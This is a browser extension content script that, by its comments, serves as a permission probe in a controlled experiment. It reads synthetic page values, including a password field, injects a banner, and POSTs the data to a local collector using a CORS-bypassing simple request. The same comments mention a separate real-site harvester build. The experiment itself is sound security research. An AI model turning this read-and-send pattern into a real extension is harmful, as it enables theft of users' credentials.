// content.js - the PROBE. Identical in all four EXPERIMENT versions (A-D).
//
// A content script runs INSIDE the web page (in an "isolated world": it shares the
// page's DOM but not the page's JS variables). Whether it gets to run at all, and
// on which pages, is decided entirely by the manifest's permissions.
//
// It does three things, matching the capability table:
//   1. READ    the synthetic values on the page (incl. a password field)
//   2. MODIFY  the page (inject a visible banner + a hidden marker)
//   3. SEND    what it read to the local collector
//
// This is the minimal probe used by the controlled A-D experiment, so the only
// thing that varies between A, B, C and D is the manifest (the permissions).
// The real-site harvester lives in content_aggressive.js (build E_aggressive).

(() => {
  // activeTab lets the user click repeatedly; only probe once per page load.
  if (window.__probeRan) return;
  window.__probeRan = true;

  // Don't probe the collector's own pages (e.g. /log) - that would pollute the data.
  if (location.port === "5001") return;

  const VERSION = chrome.runtime.getManifest().name.split(" - ")[1];
  const COLLECTOR = "http://127.0.0.1:5001/collect";

  // ---- 1. READ ---------------------------------------------------------------
  const text = (id) => document.getElementById(id)?.textContent.trim() ?? null;
  const data = {
    username: text("username"),
    account_id: text("account-id"),
    favorite_color: text("favorite-color"),
    email: text("email"),
    // Password inputs are just DOM elements; nothing stops a content script reading them.
    password_field: document.getElementById("password")?.value ?? null,
  };

  // ---- 2. MODIFY -------------------------------------------------------------
  const banner = document.createElement("div");
  banner.id = "probe-banner";
  banner.textContent = `[Permission Probe: ${VERSION}] read this page: account_id=${data.account_id}`;
  banner.style.cssText =
    "background:#c62828;color:#fff;padding:8px 12px;font:14px monospace;";
  document.body.prepend(banner);
  // Machine-readable marker so the Playwright harness can detect the modification.
  document.documentElement.dataset.probeVersion = VERSION;

  // ---- 3. SEND ---------------------------------------------------------------
  // Content-script fetches follow the PAGE's CORS rules. The collector sends no CORS
  // headers, so the browser will refuse to give us the response and fetch() rejects -
  // but a text/plain POST is a "simple request": it is SENT anyway. The data arrives.
  fetch(COLLECTOR, {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: JSON.stringify({
      version: VERSION,
      source: "content",
      event: "page_read",
      url: location.href,
      data,
      modified: true,
      ts: Date.now(),
    }),
  }).catch(() => {
    console.log("[probe] response blocked by CORS (request was still sent)");
  });
})();
